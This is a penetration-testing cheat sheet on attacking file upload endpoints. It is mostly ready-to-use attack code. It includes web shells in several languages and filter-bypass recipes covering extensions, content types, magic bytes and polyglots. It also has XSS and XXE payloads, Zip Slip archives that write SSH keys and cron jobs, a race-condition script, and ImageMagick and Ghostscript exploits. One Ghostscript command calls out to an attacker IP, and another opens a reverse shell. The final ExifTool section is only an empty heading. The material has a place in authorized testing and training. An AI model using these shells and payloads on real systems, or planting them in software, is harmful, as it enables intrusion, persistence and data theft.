# File Upload Attacks

#FileUpload #WebSecurity #RCE #WebShell #MIME #ContentType #ZipSlip #SSTI #SSRF #ImageMagick #Ghostscript #exiftool #ffuf #BurpSuite #Polyglot

## What is this?

File upload endpoints that fail to validate file type, content, or name allow attackers to upload web shells for RCE, malicious files for client-side attacks (XSS/XXE), or DoS payloads. Goal: get server-side code execution, or escalate impact through secondary techniques (LFI+upload, polyglots, EXIF payloads). Pairs with [[File Inclusion]], [[Cross-Site Scripting (XSS)]], [[Server-Side Attacks]].

---

## Tools

| Tool | Purpose |
|---|---|
| [[Tools/Scanning/ffuf\|ffuf]] | Fuzz extensions, content-types, filenames |
| [[Tools/Web/Burpsuite\|Burp Suite]] | Intercept and modify upload requests; Intruder for extension fuzzing |
| [Turbo Intruder](https://github.com/PortSwigger/turbo-intruder) | Burp extension — race condition exploitation |
| [[Tools/Recon/exiftool\|exiftool]] | Inject payloads into EXIF metadata / embed PHP in images |
| [evilarc](https://github.com/ptoomey3/evilarc) | Build archives with traversal paths for Zip Slip |
| `file` | Check magic bytes of a file |
| `hexedit` | Manually edit binary file headers to inject payloads |

---

## Shell Payloads

### PHP

```php
<!-- Minimal one-liners -->
<?php system($_GET['cmd']); ?>
<?php echo shell_exec($_GET['cmd']); ?>
<?php echo exec($_REQUEST['cmd']); ?>

<!-- POST-based (cleaner logs) -->
<?php system($_POST['cmd']); ?>

<!-- Read file -->
<?php echo file_get_contents('/etc/passwd'); ?>
<?php echo file_get_contents('/flag.txt'); ?>
```

Upload `shell.php`, then:
```bash
curl http://target.com/uploads/shell.php?cmd=id
curl http://target.com/uploads/shell.php?cmd=cat+/etc/passwd
```

Resources:
- [phpbash](https://github.com/Arrexel/phpbash) — semi-interactive PHP shell
- [pentestmonkey/php-reverse-shell](https://github.com/pentestmonkey/php-reverse-shell) — full reverse shell

### ASPX (.NET)

```aspx
<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>
<%
    string cmd = Request["cmd"];
    Process p = new Process();
    p.StartInfo.FileName = "cmd.exe";
    p.StartInfo.Arguments = "/c " + cmd;
    p.StartInfo.UseShellExecute = false;
    p.StartInfo.RedirectStandardOutput = true;
    p.Start();
    Response.Write(p.StandardOutput.ReadToEnd());
%>
```

### JSP (Java/Tomcat)

```jsp
<%@ page import="java.io.*" %>
<%
    String cmd = request.getParameter("cmd");
    Process p = Runtime.getRuntime().exec(new String[]{"/bin/sh", "-c", cmd});
    BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream()));
    String line;
    while ((line = br.readLine()) != null) { out.println(line + "<br>"); }
%>
```

### Node.js (Express)

```javascript
// shell.js — requires express installed on the target
const {exec} = require('child_process');
app.get('/shell', (req, res) => {
    exec(req.query.cmd, (err, stdout) => res.send(stdout));
});
```

Or as a standalone file if Node is available:
```javascript
// run: node shell.js
require('http').createServer((req,res)=>{
    require('child_process').exec(
        require('url').parse(req.url,true).query.cmd,
        (_,o)=>res.end(o)
    );
}).listen(9999);
```

### Python (Flask / CGI)

```python
# Flask
from flask import Flask,request
import subprocess
app=Flask(__name__)
@app.route('/shell')
def shell():
    return subprocess.check_output(request.args.get('cmd'),shell=True)
```

```python
#!/usr/bin/env python3
# CGI — save as shell.py in cgi-bin/ (chmod +x). The stdlib `cgi` module was REMOVED in
# Python 3.13, so parse QUERY_STRING directly — this works on every Python 3:
import os, subprocess, urllib.parse
q = urllib.parse.parse_qs(os.environ.get("QUERY_STRING", ""))
print("Content-Type: text/plain\n")
print(subprocess.run(q.get("cmd", ["id"])[0], shell=True, capture_output=True, text=True).stdout)
```

---

## Attack Flow

```bash
1. Identify upload endpoint and backend language
2. Try a benign file upload — confirm it works and find the upload path
3. Try a minimal web shell upload directly
4. If blocked → bypass client-side validation
5. If still blocked → bypass server-side filters (extension, content-type, MIME)
6. After upload succeeds → locate the file and trigger execution
7. Escalate: reverse shell, LFI+upload, polyglot, etc.
```

---

## Client-Side Bypass

JS validation runs in the browser — trivially bypassed.

### Method 1: Remove validation in DevTools

```text
F12 → Inspector → find <input type="file" accept=".jpg,.png" onchange="validate()">
→ Remove `accept` attribute
→ Remove or clear `onchange` handler (delete validate() call)
→ Upload malicious file through the normal UI
```

### Method 2: Intercept in Burp

```bash
1. Upload a legitimate file (e.g., image.jpg)
2. Intercept the upload request in Burp Proxy
3. In the request body, change:
   - Filename: "image.jpg" → "shell.php"
   - File content: replace image bytes with PHP shell
   - Content-Type: image/jpeg → application/x-php (or leave as is)
4. Forward request
```

---

## Blacklist Bypass (Extension Filtering)

Server blocks specific extensions (`.php`, `.asp`, etc.) — try alternatives.

### PHP alternatives

```bash
.php .phtml .phar                         # execute on Debian/Ubuntu/Kali defaults
.php2 .php3 .php4 .php5 .php6 .php7 .php8 .pht .phtm .pgif .inc   # only if the server maps them (older/custom configs)
.shtml                                    # not PHP — Server-Side Includes, needs mod_include: <!--#exec cmd="id" -->
```

> [!warning] **Most of the alternates don't execute on a modern Debian-family Apache.** Its PHP handler is `<FilesMatch "\.ph(?:ar|p|tml)$">`. Tested against Apache + mod_php 8.4 with Kali's stock `php8.4.conf`: only `.php`, `.phtml` and `.phar` ran. `.php5`, `.php7`, `.pht` and `.phtm` came back as **plain source with a 200**. If the response is your own PHP source, the upload worked and the extension didn't. `.phps` is mapped to the source handler and then `Require all denied`, so it's a **403**, not even source disclosure, on these configs. Older/CentOS/cPanel/custom `AddHandler` configs are where the long tail pays off.

### ASP alternatives

```bash
.asp .aspx .config .cer .asa .asax .ascx .ashx .axd .asmx
```

### Case Sensitivity Bypass

Filters doing string comparison without `.toLowerCase()` miss mixed-case variants. **But the server must also *execute* the mixed-case name.** Debian's handler regex is case-sensitive, so `shell.PHP` passes a sloppy filter and is then served as **source** (verified). Case tricks pay off on **IIS/Windows** (case-insensitive) and on Apache configs that map PHP via `AddType`/`AddHandler`, where mod_mime extension matching is case-insensitive:

```bash
shell.PHP   shell.Php   shell.pHp   shell.PhP
shell.ASP   shell.Asp   shell.ASPX  shell.Aspx
```

Generate mixed-case wordlist:
```bash
# Python one-liner — all case permutations of "php"
python3 -c "
from itertools import product
ext = 'php'
perms = [''.join(c) for c in product(*[(ch.lower(), ch.upper()) for ch in ext])]
[print(f'shell.{p}') for p in perms]
" > case_wordlist.txt
```

### Fuzz extensions with ffuf

ffuf has **no multipart `-F` flag**; it fuzzes a **raw request file** instead (`-request`). Capture the upload in Burp, use *Copy to file* (it keeps the CRLFs multipart needs), and put `FUZZ` where the extension goes:

```text
# req.txt
POST /upload.php HTTP/1.1
Host: target.com
Content-Type: multipart/form-data; boundary=----X

------X
Content-Disposition: form-data; name="file"; filename="shellFUZZ"
Content-Type: image/jpeg

<?php system($_GET['cmd']); ?>
------X--
```

```bash
# SecLists web-extensions.txt entries already start with "." -> filename="shellFUZZ"
ffuf -request req.txt -request-proto http \
  -w /usr/share/seclists/Discovery/Web-Content/web-extensions.txt:FUZZ \
  -fr 'not allowed|invalid'          # drop the rejection message (or -mr on the success string)
```

> [!note] Verified on ffuf 2.1.0 against a local upload page that blocks `php/phtml/phar`: `-fr 'not allowed'` returned exactly the accepted extensions (`jpg`, `png`, `php5`). Upload-accepted ≠ executes; follow each hit with a request to the stored file.

### Fuzz with Burp Intruder

```text
1. Capture upload request in Burp → Send to Intruder
2. Mark the extension in the filename as payload position:
   Content-Disposition: form-data; name="file"; filename="shell.§php§"
3. Payload: Simple list → paste PHP/ASP extension list
4. Start attack → sort by Response length to find anomalies
```

---

## Whitelist Bypass

Server only allows specific extensions — trick it into accepting executable files.

### Double Extension

```text
shell.jpg.php     → beats a filter that only checks ".jpg" is PRESENT (unanchored regex / `strpos`);
                    the name still ENDS in .php, so a normal handler executes it (verified)
shell.php.jpg     → executes only when Apache maps PHP with `AddHandler ... .php` — mod_mime
                    then honours EVERY extension in the name, so ".php" anywhere counts (verified).
                    Under the Debian FilesMatch default it is just served as source.
shell.php%00.jpg  → null byte truncates at %00 (PHP < 5.3.4)
```

### Filename Length Truncation

This works only when the **application** shortens the name *after* validating it, e.g. `substr($name, 0, 100)`, a `VARCHAR(100)` column the stored path is rebuilt from, or a framework "max length" sanitiser. **The OS does not silently truncate.** On Linux a name over 255 bytes fails outright with `ENAMETOOLONG` (verified), and a name of exactly 255 bytes is stored as-is with its `.jpg` intact. So first find the app's limit (upload names of increasing length and watch where the stored name gets cut), then make `.php` end exactly at that limit:

```bash
# App truncates to N chars: put ".php" so it ENDS at position N, then the allowed ext beyond it
N=100; python3 -c "n=$N; b='shell'; print(b + 'A'*(n-len(b)-4) + '.php' + '.jpg')"
# validated as "...AAA.php.jpg" (ends .jpg) -> truncated to the first 100 chars -> "...AAA.php"
```

### Character Injection

Inject special chars between extensions to confuse filter:

```bash
%20  %0a  %00  %0d0a  /  .\  .  …  :
```

Generate a wordlist automatically:

```bash
for char in '%20' '%0a' '%00' '%0d0a' '/' '.\\' '.' '...' ':'; do
    for ext in '.php' '.php3' '.php4' '.php5' '.php7' '.php8' '.pht' '.phar' '.phpt' '.pgif' '.phtml' '.phtm'; do
        echo "shell${char}${ext}.jpg" >> upload_wordlist.txt
        echo "shell${ext}${char}.jpg" >> upload_wordlist.txt
        echo "shell.jpg${char}${ext}" >> upload_wordlist.txt
        echo "shell.jpg${ext}${char}" >> upload_wordlist.txt
    done
done
```

Fuzz with generated list:

```bash
# raw-request method (ffuf has no -F) — these entries are WHOLE names, so the template is filename="FUZZ"
ffuf -request req.txt -request-proto http -w upload_wordlist.txt:FUZZ -fr 'not allowed|invalid'
```

### Windows Filename Quirks (IIS / .NET)

Windows silently drops **trailing dots and spaces** from filenames, and NTFS supports **alternate data streams** — both defeat filters that validated the *submitted* name but let the OS decide the *stored* name:

```text
shell.aspx.         → saved as shell.aspx   (trailing dot stripped)
shell.aspx<space>   → saved as shell.aspx   (trailing space stripped)
shell.aspx::$DATA   → writes the default data stream → lands as shell.aspx
shell.asp;.jpg      → legacy IIS 6 semicolon parse bug → executes as shell.asp
```

> [!tip] Combine with case (`shell.AspX.`) — some filters lowercase *or* trim, rarely both.

### .htaccess Upload (Apache)

If `.htaccess` can be uploaded, force Apache to execute a custom extension as PHP:

```apache
# Upload this as .htaccess — mod_php
AddType application/x-httpd-php .jpg

# PHP-FPM stacks ignore that MIME type; hand the extension to the FPM socket instead
# (socket path from the target's /etc/apache2/conf-enabled/php*-fpm.conf, read via LFI if you can):
<FilesMatch "\.jpg$">
  SetHandler "proxy:unix:/run/php/php8.2-fpm.sock|fcgi://localhost"
</FilesMatch>
```

Then upload `shell.jpg` containing PHP code. Apache executes it **only if `AllowOverride` permits `FileInfo`** in that directory. Verified: the identical `.htaccess` executed `shell.jpg` under `AllowOverride FileInfo` and was **ignored** under `AllowOverride None`, which is the Debian default for `/var/www`. A clean "it uploaded but nothing changed" is that directive, not your syntax.

### web.config Upload (IIS)

```xml
<?xml version="1.0" encoding="UTF-8"?>
<configuration>
   <system.webServer>
      <handlers accessPolicy="Read, Script, Write">
         <add name="web_config" path="*.config" verb="*" modules="IsapiModule"
              scriptProcessor="%windir%\system32\inetsrv\asp.dll"
              resourceType="Unspecified" requireAccess="Write" preCondition="bitness64" />
      </handlers>
      <security>
         <requestFiltering>
            <fileExtensions>
               <remove fileExtension=".config" />
            </fileExtensions>
         </requestFiltering>
      </security>
   </system.webServer>
</configuration>
<%
Set oScript = Server.CreateObject("WScript.Shell")
Response.Write(oScript.Exec("cmd.exe /c " & Request("cmd")).StdOut.ReadAll())
%>
```

> [!note] `Execute(...)` (as this payload was often copied) would run the command's *output* as VBScript; `Response.Write` is what returns it. The handler routes `.config` to **classic ASP** (`asp.dll`), which is an optional IIS role feature, not installed by default. No ASP feature, no execution.

---

## Content-Type Bypass

Server checks the `Content-Type` header in the request.

### Manual

In Burp — change the header in the upload request:
```bash
Content-Type: application/x-php
→ change to →
Content-Type: image/jpeg
```

### Fuzz Content-Type with ffuf

```bash
# Get content-type list
wget https://raw.githubusercontent.com/danielmiessler/SecLists/master/Discovery/Web-Content/web-all-content-types.txt

# Extract image content types only
grep 'image/' web-all-content-types.txt > image-content-types.txt

# Fuzz
# same raw-request method as the extension fuzz — FUZZ goes in the PART's Content-Type line:
#   Content-Disposition: form-data; name="file"; filename="shell.php"
#   Content-Type: FUZZ
ffuf -request req.txt -request-proto http -w image-content-types.txt:FUZZ -fr 'not allowed|invalid'
```

---

## MIME-Type Bypass (Magic Bytes)

Server reads the actual file **content** (via libmagic/`finfo`, PHP `getimagesize()`, or an image library) to determine type. Prepend the target format's **magic bytes** so the file sniffs as an image while still running as code.

> [!tip] **Why prepending works for RCE, not just for passing the check** — the PHP interpreter ignores everything before the first `<?php` tag, so `GIF89a\n<?php system($_GET['cmd']); ?>` sniffs as a GIF **and** executes as PHP. The magic bytes are inert leading noise to the language but a valid header to the type check. (Same idea for any interpreter that scans for its own opening tag.)

### Step 0 — which check is the server doing? (this decides how many bytes you need)

| Check | What satisfies it | Bytes required |
|---|---|---|
| `file` / libmagic / PHP `finfo` | a recognisable **signature** | a few bytes (table below) |
| PHP `getimagesize()` / image libraries | a header it can read **dimensions** from | a structurally-valid header |

`getimagesize()` is the stricter of the two — a bare signature is often **not** enough. When unsure, start from a **real tiny image** and inject into it (exiftool / `cat`), which satisfies both.

### Signature reference (all verified against `file`)

| Format | Prefix (ASCII) | Hex | `file` detects from | Passes `getimagesize()`? |
|---|---|---|---|---|
| **GIF** ✅ best default | `GIF89a` (also `GIF87a`, `GIF8`) | `47 49 46 38 39 61` | 4 bytes (`GIF8`) | ✔ with `GIF89a` |
| PNG | `\x89PNG\r\n\x1a\n` **+ IHDR chunk** | `89 50 4E 47 0D 0A 1A 0A` | needs IHDR chunk — **not** the 8-byte sig alone | ✔ only with IHDR |
| JPEG | `\xff\xd8\xff\xe0` (or `…\xe1`) | `FF D8 FF E0` | **4 bytes** — `FF D8 FF` alone is *not* enough | ✖ needs a full frame |
| PDF | `%PDF-` | `25 50 44 46 2D` | 5 bytes | n/a |
| BMP | `BM` + size fields | `42 4D` | needs size fields, not `BM` alone | ✔ with header |
| WebP | `RIFF????WEBP` | `52 49 46 46 … 57 45 42 50` | 12 bytes | ✔ |
| ZIP / DOCX / JAR | `PK\x03\x04` | `50 4B 03 04` | 4 bytes | n/a |

> [!warning] **Two mistakes to avoid** — `printf '\xff\xd8\xff' > shell.php` does **not** make `file` call it a JPEG (it reports `ISO-8859 text`); JPEG needs the 4th byte (`\xe0`/`\xe1`). And the bare 8-byte PNG signature is likewise **not** detected as PNG — it needs an `IHDR` chunk. Default to `GIF89a` (shortest reliable prefix) or inject into a real image.

### Ready-to-paste recipes

```bash
# GIF — shortest reliable bypass; passes file AND getimagesize()
printf 'GIF89a\n' > shell.php && echo '<?php system($_GET["cmd"]); ?>' >> shell.php

# JPEG — need the 4th byte; 3 bytes ('\xff\xd8\xff') is NOT enough for `file`
printf '\xff\xd8\xff\xe0\x00\x10JFIF\x00\x01' > shell.php
echo '<?php system($_GET["cmd"]); ?>' >> shell.php

# PDF
printf '%%PDF-1.5\n' > shell.php && echo '<?php system($_GET["cmd"]); ?>' >> shell.php

# Robust (beats getimagesize() + finfo): inject into a REAL image so it stays a valid image
exiftool -Comment='<?php system($_GET["cmd"]); ?>' real.jpg -o shell.php.jpg
#  or append your PHP after a genuine image (polyglot) — real header, real dimensions:
cat real.gif shell.php > shell.gif
```

### Hex-editing the header (patch bytes in place)

`printf`/`cat` **prepend** — fine when extra leading bytes are harmless (GIF + PHP). Reach for a hex editor when you must instead **overwrite bytes in place without changing the file length**: a format whose header stores internal offsets (prepending shifts everything and corrupts it), fixing a single rejected/wrong header byte on a file you want to keep intact, or injecting into a specific marker of a *real* image the server will re-parse (e.g. the JPEG comment segment `FF FE`, which survives some re-encoding that a trailing append does not).

**Easiest for upload attacks — Burp's Hex tab.** Intercept the upload, switch the message editor to **Hex**, edit the file's raw bytes right in the request (fix the magic number, drop a payload into a marker), and forward. No local files, no re-upload dance.

**CLI, always present — `xxd` round-trip** (length-preserving; `hexedit`/`bless`/`ghex`/ImHex aren't on a default Kali — `apt install hexedit` if you want the interactive one):

```bash
xxd shell.php > shell.hex                 # dump to editable hex
#   edit offset 0 in $EDITOR: set the first bytes to the target signature,
#   e.g. turn '5858 5858 5858' into GIF89a → '4749 4638 3961'
xxd -r shell.hex > shell.php              # rebuild — byte count is unchanged

# non-interactive same edit (patch offset 0 to GIF89a), verified length-preserving:
xxd shell.php | sed 's/^00000000: 5858 5858 5858/00000000: 4749 4638 3961/' | xxd -r > out.php
file -b out.php                           # => "GIF image data, version 89a"
```

> [!tip] Magic bytes live at **offset 0** — patch the very first line of the dump. To embed a payload *inside* a genuine JPEG instead, find the `FF FE` comment marker (`xxd real.jpg | grep -n 'fffe'`), and write your bytes into that segment so the surrounding image structure — and its real dimensions for `getimagesize()` — stays intact.

### Confirm BEFORE you upload

```bash
file shell.php                                     # want "GIF image data" / "JPEG image data" / etc.
php -r 'var_dump(getimagesize("shell.php"));'      # non-false => passes getimagesize()
xxd shell.php | head -2                             # eyeball the leading bytes
```

### Inject a payload into a real image (exiftool)

```bash
# PHP into EXIF comment of a real image (survives getimagesize + finfo)
exiftool -Comment='<?php system($_GET["cmd"]); ?>' image.jpg -o shell.jpg

# XSS into EXIF comment (fires if the metadata is later reflected as HTML)
exiftool -Comment=' "><img src=1 onerror=alert(window.origin)>' HTB.jpg
```

---

## Limited File Uploads

When you can upload files but they won't be executed — attack what processes/renders them.

### Attack Surface by File Type

| Attack | File Types |
|---|---|
| XSS | HTML, JS, SVG, GIF, JPG (via EXIF) |
| XXE / SSRF | XML, SVG, PDF, PPT, DOC |
| DoS | ZIP, JPG, PNG |

### SVG — XSS

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd">
<svg xmlns="http://www.w3.org/2000/svg" version="1.1" width="1" height="1">
    <rect x="1" y="1" width="1" height="1" fill="green" stroke="black" />
    <script type="text/javascript">alert(window.origin);</script>
</svg>
```

### SVG — XXE (read local file)

> [!note] Only fires if the **server parses** the SVG with external entities enabled: a PHP `simplexml`/`DOMDocument` call with `LIBXML_NOENT`, an old Java/.NET parser, or an image pipeline that rasterises SVG. Modern libxml2 does not load external entities by default. Browser rendering is the XSS case above, not XXE.

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<svg xmlns="http://www.w3.org/2000/svg">&xxe;</svg>
```

### SVG — XXE via PHP filter (read PHP source)

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=index.php"> ]>
<svg xmlns="http://www.w3.org/2000/svg">&xxe;</svg>
```

Decode the base64 response:
```bash
echo "<base64_output>" | base64 -d
```

### EXIF — XSS

```bash
exiftool -Comment=' "><img src=1 onerror=alert(window.origin)>' HTB.jpg
```

It fires wherever the app later **renders that metadata into HTML** without encoding, such as an image-details page or an admin gallery showing EXIF fields. The image file itself, served as `image/jpeg`, never executes it.

### Filename — Stored XSS

When the app reflects the filename back in HTML (upload success message, file list, gallery), a payload in the filename itself triggers stored XSS in any user who views the page.

```bash
# Rename file to XSS payload before uploading
"><img src=x onerror=alert(window.origin)>.jpg
"><script>alert(1)</script>.jpg
';alert(1)//.jpg

# In Burp — intercept upload, change filename parameter:
Content-Disposition: form-data; name="file"; filename=""><img src=x onerror=alert(1)>.jpg"

# If the app stores the original filename and shows it to admins:
# → stored XSS in the admin panel — high impact
```

> [!tip]
> Test this even when you can't execute server-side code. If admins review uploaded files and the filename is rendered unsanitized, this becomes an XSS→session hijack chain targeting privileged users.

---

## Polyglot Files

Valid in multiple formats — bypasses both extension and MIME validation.

```bash
# Create a JPG+PHP polyglot
# Method 1: prepend JPEG magic bytes (need the 4th byte — see Magic Bytes section)
printf '\xff\xd8\xff\xe0\x00\x10JFIF\x00\x01' > polyglot.php
cat shell.php >> polyglot.php

# Method 2: use exiftool to embed PHP in a real JPG
exiftool -Comment='<?php system($_GET["cmd"]); ?>' real.jpg -o polyglot.php

# Method 3: manual hex editor — add PHP to end of valid JPEG
# Many parsers stop at JPEG EOI marker 0xFFD9; append PHP after it
cat real.jpg shell.php > polyglot.php
```

Verify it's detected as JPEG:
```bash
file polyglot.php    # should say JPEG image data
```

---

## Upload Path Discovery

If the upload location isn't disclosed in the response:

```bash
# Try common paths
ffuf -u http://target.com/FUZZ/shell.php -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -mc 200

# Common upload dirs
/uploads/ /upload/ /files/ /images/ /img/ /media/ /assets/
/content/ /static/ /data/ /user/ /profile/

# Grep response for path leakage
curl -s -X POST http://target.com/upload.php -F "file=@shell.php" | grep -oP '\/[\w/]+\.php'
```

---

## LFI + Upload Chaining

When direct execution is blocked but LFI exists — upload to a readable path, include via LFI.

```bash
# Step 1: upload shell disguised as image
curl -X POST http://target.com/upload.php -F "file=@shell.php.jpg;type=image/jpeg"

# Step 2: find the upload path (e.g., /uploads/shell.php.jpg)

# Step 3: include via LFI
curl "http://target.com/page.php?file=../uploads/shell.php.jpg"

# Step 4: pass command
curl "http://target.com/page.php?file=../uploads/shell.php.jpg&cmd=id"
```

---

## Race Condition

Upload a file that gets validated then deleted — execute it in the window between upload and deletion.

```python
# Turbo Intruder — send the upload (the request you right-clicked) and a burst of GETs to the
# stored file in ONE gated release. Without gate='...' on each queue() call, openGate() has
# nothing to release and the requests just go out sequentially.
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           engine=Engine.BURP2)          # HTTP/2 single-packet attack
    trigger = 'GET /uploads/shell.php?cmd=id HTTP/2\r\nHost: target.com\r\n\r\n'
    engine.queue(target.req, gate='race1')               # the upload
    for i in range(10):
        engine.queue(trigger, gate='race1')              # hits on the not-yet-deleted file
    engine.openGate('race1')

def handleResponse(req, interesting):
    if 'uid=' in req.response:
        table.add(req)
```

> [!tip] No Turbo Intruder? Burp Repeater does the same: put the upload and several copies of the GET in one **tab group** and choose **Send group in parallel (single-packet attack)**.

Workflow:
```text
1. Intercept upload request → Send to Turbo Intruder
2. Simultaneously: queue upload + GET to the upload path
3. Engine.openGate() fires all requests at once
4. If execution response arrives before deletion → RCE
```

---

## Filename Path Traversal (Direct)

Separate from Zip Slip — the multipart `filename` field **itself** can carry traversal. Naive handlers do `save(upload_dir + filename)`, so `../` in the name escapes the upload directory or overwrites an existing file. No archive needed.

```text
# In Burp, edit the Content-Disposition filename:
Content-Disposition: form-data; name="file"; filename="../../../../var/www/html/shell.php"

# Escape a locked-down uploads dir into the web root, or overwrite a known file:
filename="../config.php"                 → overwrite app config
filename="../../.ssh/authorized_keys"    → SSH persistence (if the worker can write there)
filename="....//....//shell.php"         → defeat a single-pass `../` stripper
```

> [!warning] Overwriting live files is destructive and can break the app — prefer escaping *into* a new path (RCE) over clobbering an existing one; on real engagements confirm the target and keep the original. Pairs with the archive form below ([[#Zip Slip (Path Traversal via Archive)]]).

---

## Zip Slip (Path Traversal via Archive)

If the application extracts zip/tar archives, filenames inside the archive can contain path traversal sequences. The server extracts the file outside the intended directory — can overwrite arbitrary files.

```bash
# Create a malicious zip with path traversal filename
# Method 1: evilarc (python script — git clone, not pip). It is PYTHON 2 (print statements).
git clone https://github.com/ptoomey3/evilarc
# -o = target OS (unix/win), -d = traversal depth, -p = path prefix, -f = output archive
python2 evilarc/evilarc.py shell.php -o unix -d 6 -p var/www/html/ -f evil.zip

# Method 2: manual with Python
python3 -c "
import zipfile
with zipfile.ZipFile('evil.zip','w') as z:
    z.write('shell.php', '../../var/www/html/shell.php')
"

# Method 3: Info-ZIP keeps a relative ../ path exactly as you give it (verified) —
# so stand N levels deep and zip the file by its ../ path:
mkdir -p a/b && cp shell.php . && (cd a/b && zip ../../evil.zip ../../shell.php)
unzip -l evil.zip            # entry name: ../../shell.php
```

Targets to overwrite:
```text
/var/www/html/shell.php       → web root (RCE)
/etc/cron.d/backdoor          → cron job
~/.ssh/authorized_keys        → SSH persistence
/etc/passwd                   → overwrite with custom root entry
```

> [!note] Every target writes **as the extracting process**. `/etc/passwd` and `/etc/cron.d/` need the extractor to run as root, which is a background worker or a root cron job doing the unzip, not the web user. As `www-data`, aim at the web root or the app's own config/code.

---

## ImageMagick — ImageTragick (CVE-2016-3714)

If the server uses ImageMagick to process/resize uploaded images, it may be vulnerable to command injection via crafted image files.

```bash
# Check if ImageMagick is in use (look for convert/identify calls in errors/headers)
# Fixed in 6.9.3-10 / 7.0.1-1 — anything earlier is vulnerable

# Method 1: MVG polyglot payload (most common)
cat > exploit.mvg << 'EOF'
push graphic-context
viewbox 0 0 640 480
fill 'url(https://example.com/image.jpg"|id; ")'
pop graphic-context
EOF

# Method 2: the 2016 advisory's trick was simply naming the MVG "exploit.jpg" (vulnerable-era
# builds content-sniffed it). Do NOT prepend JPEG magic bytes — that makes it parse as a JPEG.
# Note that on a current build an MVG named .jpg is decoded as JPEG (verified on 7.1.2), so this
# variant only matters on genuinely old, vulnerable installs anyway.

# Method 3 (separate bug — CVE-2020-29599, IM < 6.9.11-40 / 7.0.10-40): shell injection via the
# PDF "authenticate" password, reached through an MSL/SVG wrapper. Needs Ghostscript for pdf:
cat > exploit.svg << 'EOF'
<image authenticate='ff" `id > /tmp/pwned`;"'>
  <read filename="pdf:/etc/passwd"/>
  <get width="base-width" height="base-height" />
  <resize geometry="400x400" />
  <write filename="test.png" />
  <svg width="700" height="700" xmlns="http://www.w3.org/2000/svg">
    <image xlink:href="msl:exploit.svg" height="100" width="100"/>
  </svg>
</image>
EOF
```

Check for successful execution:
```bash
# Look for /tmp/pwned or OOB callback
curl "http://target.com/uploads/exploit.jpg"
# Or use a Burp Collaborator/interactsh URL in the payload
```

> [!note] ImageTragick is from 2016 and long patched on anything maintained. The two below are the image-processing bugs actually worth testing on a modern target.

### ImageMagick PNG Arbitrary File Read (CVE-2022-44268)

If ImageMagick *resizes or converts* an uploaded PNG, a `tEXt` chunk whose keyword is `profile` makes it treat the accompanying string as a **filename** and embed that file's contents into the output image as a raw profile. Upload the PNG, let the server process it, download the result, and read the file back out. Affects ImageMagick up to 7.1.0-49 — no code execution, but arbitrary file read as the web user is usually enough to reach config files and keys.

```bash
# Build the malicious PNG
git clone https://github.com/entr0pie/CVE-2022-44268
cd CVE-2022-44268
pip install pypng            # it imports `png` (use a venv on Kali — system pip is blocked)
python3 CVE-2022-44268.py /etc/passwd
# reads the repo's source.png, writes output.png with the profile chunk pointing at /etc/passwd

# Upload it, let the app resize/convert it, then fetch the processed copy
curl -s -X POST http://<TARGET>/upload -F "file=@output.png"
curl -s http://<TARGET>/uploads/processed_image.png -o out.png

# Extract the embedded profile. Don't grep `identify -verbose`: current ImageMagick (7.1.2)
# prints only "Profile-txt: N bytes", not the hex. Read the PNG text chunk directly instead:
cat > rawprofile.py <<'EOF'
import sys, struct, zlib
d = open(sys.argv[1], 'rb').read(); p = 8
while p < len(d):
    n, t = struct.unpack('>I4s', d[p:p+8]); body = d[p+8:p+8+n]; p += 12 + n
    if t in (b'tEXt', b'zTXt'):
        key, _, val = body.partition(b'\x00')
        if t == b'zTXt': val = zlib.decompress(val[1:])
        if key.startswith(b'Raw profile type'):          # body = "", name, length, hex lines...
            sys.stdout.buffer.write(bytes.fromhex(''.join(val.decode().split('\n')[3:])))
EOF
python3 rawprofile.py out.png
# verified on a test PNG before AND after an ImageMagick 7.1.2 re-encode (the server-side step)
```

> [!tip] The file only comes back if the server returns the *processed* image to you. If the app resizes on upload but never serves the result, this is a dead end — confirm you can retrieve the output before spending time on it.

### Ghostscript Command Injection via ImageMagick (CVE-2023-36664)

ImageMagick **delegates PostScript/EPS/PDF handling to Ghostscript by default**, so any app that runs uploads through ImageMagick inherits Ghostscript's attack surface whether the developers know it or not. Ghostscript ≤ 10.01.2 fails to validate permissions for pipe devices, so a filename beginning with `%pipe%` or `|` executes as a shell command.

```bash
# Generate a malicious EPS
git clone https://github.com/jakabakos/CVE-2023-36664-Ghostscript-command-injection
cd CVE-2023-36664-Ghostscript-command-injection
# --generate REQUIRES -x ps|eps; the script appends the extension itself (-f exploit -> exploit.eps)
python3 CVE_2023_36664_exploit.py --generate -x eps -f exploit --payload "curl http://10.10.14.5:8001/pwned"

# Built-in reverse shell mode (-r with -ip/-port; can't be combined with --payload)
python3 CVE_2023_36664_exploit.py --generate -x eps -f exploit -r -ip 10.10.14.5 -port 9001

# Upload — it fires when the server converts/thumbnails the file
curl -s -X POST http://<TARGET>/upload -F "file=@exploit.eps"
```

> [!tip] Rename to `.jpg`/`.png` if the upload filter only checks the extension — ImageMagick sniffs content, so it will still route the file to the Ghostscript delegate. This is why an "images only" whitelist does not close this off.

> [!warning] Affects Ghostscript **through 10.01.2**; fixed in **10.02.0**. Version-check first via an error message or `identify -version` output if you can reach it, because blind attempts are noisy and land in the target's logs.

> [!note] **ImageMagick's `policy.xml` decides whether Ghostscript is reachable at all.** Debian/Ubuntu's ImageMagick-6 packages have long shipped `rights="none"` for the `PS`/`EPS`/`PDF`/`XPS` coders, which kills this path. Kali's ImageMagick 7.1.2 policy blocks only `HTTP`/`HTTPS` and `@`-file reads and leaves PS/EPS/PDF enabled (verified). If you can read the target's `/etc/ImageMagick-*/policy.xml` through another bug, check before firing.

### ExifTool RCE via Metadata Parsing (CVE-2021-22204)

